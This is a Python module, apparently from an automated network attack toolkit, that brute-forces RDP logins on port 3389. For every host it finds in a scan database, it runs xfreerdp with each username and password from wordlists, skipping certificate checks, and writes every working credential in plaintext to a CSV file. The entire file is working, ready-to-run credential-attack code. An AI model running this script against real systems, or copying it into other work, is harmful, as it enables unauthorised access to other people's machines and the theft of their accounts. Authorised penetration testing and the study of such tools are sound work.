"""
rdp_connector.py - This script performs a brute force attack on RDP services (port 3389) to find accessible accounts using various user credentials. It logs the results of successful connections.
"""

import os
import subprocess
import threading
import logging
import time
from rich.console import Console
from rich.progress import Progress, BarColumn, TextColumn, SpinnerColumn
from queue import Queue
from shared import SharedData
from logger import Logger
from actions.connector_utils import CredentialChecker
from actions.credential_engine import load_active_wordlists, run_credential_attempts

# Configure the logger
logger = Logger(name="rdp_connector.py", level=logging.DEBUG)

# Define the necessary global variables
b_class = "RDPBruteforce"
b_module = "rdp_connector"
b_status = "brute_force_rdp"
b_port = 3389
b_parent = None

class RDPBruteforce:
    """
    Class to handle the RDP brute force process.
    """
    def __init__(self, shared_data):
        self.shared_data = shared_data
        self.rdp_connector = RDPConnector(shared_data)
        logger.info("RDPConnector initialized.")

    def bruteforce_rdp(self, ip, port):
        """
        Run the RDP brute force attack on the given IP and port.
        """
        logger.info(f"Running bruteforce_rdp on {ip}:{port}...")
        return self.rdp_connector.run_bruteforce(ip, port)
    
    def execute(self, ip, port, row, status_key):
        """
        Execute the brute force attack and update status.
        Optimization: Skip bruteforce if valid credentials already exist for this host.
        """
        logger.info(f"Executing RDPBruteforce on {ip}:{port}...")
        
        # Check if we already have valid credentials for this host
        existing_creds = CredentialChecker.check_existing_credentials(
            self.shared_data.rdpfile, ip
        )
        if existing_creds:
            logger.info(f"RDP credentials already exist for {ip} - verifying instead of bruteforcing...")
            # Verify credentials still work
            if self._verify_credentials(ip, existing_creds):
                logger.success(f"Existing RDP credentials verified for {ip}: {len(existing_creds)} account(s)")
                return 'success'
            else:
                logger.warning(f"Existing credentials for {ip} no longer valid, will re-bruteforce")
        
        self.shared_data.ragnarorch_status = "RDPBruteforce"
        success, results = self.bruteforce_rdp(ip, port)
        return 'success' if success else 'failed'
    
    def _verify_credentials(self, ip, credentials):
        """Verify that existing credentials still work (quick check)."""
        for user, password in credentials:
            if self.rdp_connector.rdp_connect(ip, user, password):
                logger.debug(f"Verified RDP credential for {ip}: {user}")
                return True
        return False

class RDPConnector:
    """
    Class to manage the connection attempts and store the results.
    """
    def __init__(self, shared_data):
        self.shared_data = shared_data

        # self.scan is (re)built by load_scan_file() before every use, so it is
        # not built here. That keeps pandas off the startup path: the connector
        # is instantiated at boot by the orchestrator, but pandas is only imported
        # when an attack action actually runs (saves ~44 MB RSS; measured 111MB->67MB startup on this box).
        self.scan = None

        self.users, self.passwords = load_active_wordlists(shared_data)

        self.lock = threading.RLock()
        self.rdpfile = shared_data.rdpfile
        # If the file doesn't exist, it will be created
        if not os.path.exists(self.rdpfile):
            logger.info(f"File {self.rdpfile} does not exist. Creating...")
            with open(self.rdpfile, "w") as f:
                f.write("MAC Address,IP Address,Hostname,User,Password,Port\n")
        self.results = []  # List to store results temporarily
        self._pending_results = []
        self.queue = Queue()
        self.console = Console()

    def load_scan_file(self):
        """
        Load from SQLite database and filter for RDP ports.
        """
        import pandas as pd  # lazy: keeps ~44MB pandas out of RAM until an attack action runs
        data = self.shared_data.read_data()
        self.scan = pd.DataFrame(data)
        if "Ports" not in self.scan.columns:
            self.scan["Ports"] = None
        self.scan = self.scan[self.scan["Ports"].str.contains("3389", na=False)]

    def rdp_connect(self, adresse_ip, user, password):
        """
        Attempt to connect to an RDP service using the given credentials.
        """
        command = [
            "xfreerdp", f"/v:{adresse_ip}", f"/u:{user}", f"/p:{password}",
            "/cert:ignore", "+auth-only",
        ]
        try:
            process = subprocess.Popen(command, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
            try:
                process.communicate(timeout=30)
            except subprocess.TimeoutExpired:
                process.kill()
                process.communicate()
                return False
            return process.returncode == 0
        except (subprocess.SubprocessError, OSError):
            return False

    def run_bruteforce(self, adresse_ip, port):
        self.load_scan_file()  # Reload the scan file to get the latest IPs and ports

        rows = self.scan[self.scan['IPs'] == adresse_ip]
        if rows.empty:
            logger.warning(f"IP {adresse_ip} not present in scan cache; skipping RDP bruteforce")
            return False, []
        mac_address = rows['MAC Address'].values[0]
        hostname = rows['Hostnames'].values[0]

        self.results = []
        self._pending_results = []
        self.users, self.passwords = load_active_wordlists(self.shared_data)

        def on_success(user, password, detail):
            entry = [mac_address, adresse_ip, hostname, user, password, port]
            with self.lock:
                self.results.append(entry)
                self._pending_results.append(entry)
                logger.success(f"Found credentials for IP: {adresse_ip} | User: {user} | Password: {password}")
                self.save_results()
                self.removeduplicates()

        result = run_credential_attempts(
            self.shared_data,
            "rdp",
            adresse_ip,
            self.users,
            self.passwords,
            lambda user, password: self.rdp_connect(adresse_ip, user, password),
            on_success=on_success,
            stop_on_first_success=False,
            log=logger,
        )
        with self.lock:
            self.save_results()
            self.removeduplicates()
            results = list(self.results)
        return bool(result.get("success")), results  # Return True and the list of successes if at least one attempt was successful

    def save_results(self):
        """
        Save the results of successful connection attempts to a CSV file.
        """
        import pandas as pd  # lazy: keeps ~44MB pandas out of RAM until an attack action runs
        if not self._pending_results:
            return
        df = pd.DataFrame(self._pending_results, columns=['MAC Address', 'IP Address', 'Hostname', 'User', 'Password', 'Port'])
        df.to_csv(self.rdpfile, index=False, mode='a', header=not os.path.exists(self.rdpfile))
        self._pending_results.clear()

    def removeduplicates(self):
        """
        Remove duplicate entries from the results CSV file.
        """
        import pandas as pd  # lazy: keeps ~44MB pandas out of RAM until an attack action runs
        df = pd.read_csv(self.rdpfile)
        df.drop_duplicates(inplace=True)
        df.to_csv(self.rdpfile, index=False)

if __name__ == "__main__":
    shared_data = SharedData()
    try:
        rdp_bruteforce = RDPBruteforce(shared_data)
        logger.info("Démarrage de l'attaque RDP... sur le port 3389")
        
        # Load the netkb file and get the IPs to scan
        ips_to_scan = shared_data.read_data()
        
        # Execute the brute force on each IP
        for row in ips_to_scan:
            ip = row["IPs"]
            logger.info(f"Executing RDPBruteforce on {ip}...")
            rdp_bruteforce.execute(ip, b_port, row, b_status)
        
        logger.info(f"Nombre total de succès: {len(rdp_bruteforce.rdp_connector.results)}")
        exit(len(rdp_bruteforce.rdp_connector.results))
    except Exception as e:
        logger.error(f"Erreur: {e}")
